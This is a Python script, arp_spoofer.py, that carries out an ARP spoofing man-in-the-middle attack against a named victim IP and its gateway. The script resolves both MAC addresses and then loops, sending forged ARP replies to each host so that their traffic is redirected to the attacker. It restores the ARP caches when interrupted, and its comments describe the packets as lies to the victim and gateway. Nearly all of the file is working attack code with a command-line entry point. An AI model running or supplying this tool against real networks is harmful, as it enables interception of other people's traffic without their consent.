# arp_spoofer.py
from scapy.all import get_if_hwaddr
from get_mac import get_mac
from spoof import spoof, restore
import time, sys

def run(victim_ip, gateway_ip, interval=1.5):
    # Look up both MACs before the loop starts — we don't want to
    # send ARP Requests during the attack, as that's noisy and slow
    print("[*] Resolving MAC addresses...")
    victim_mac  = get_mac(victim_ip)
    gateway_mac = get_mac(gateway_ip)

    if not victim_mac or not gateway_mac:
        print("[!] Could not resolve one or both MAC addresses. Are both hosts up?")
        sys.exit(1)

    print(f"[+] Victim  : {victim_ip}  ({victim_mac})")
    print(f"[+] Gateway : {gateway_ip} ({gateway_mac})")
    print(f"\n[*] Spoofing... Press Ctrl+C to stop and restore.\n")

    sent = 0
    try:
        while True:
            # Lie to the victim: "the gateway's IP is at my MAC"
            spoof(victim_ip,  gateway_ip, victim_mac)
            # Lie to the gateway: "the victim's IP is at my MAC"
            spoof(gateway_ip, victim_ip,  gateway_mac)
            sent += 2
            print(f"  [*] Packets sent: {sent}", end="\r")
            time.sleep(interval)

    except KeyboardInterrupt:
        # Ctrl+C was pressed — restore both caches before exiting
        print(f"\n\n[*] Restoring ARP tables...")
        restore(victim_ip,  gateway_ip, victim_mac,  gateway_mac)
        restore(gateway_ip, victim_ip,  gateway_mac, victim_mac)
        print("[+] Done. ARP tables restored.")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(f"Usage: sudo python3 arp_spoofer.py <victim_ip> <gateway_ip>")
        sys.exit(1)
    run(sys.argv[1], sys.argv[2])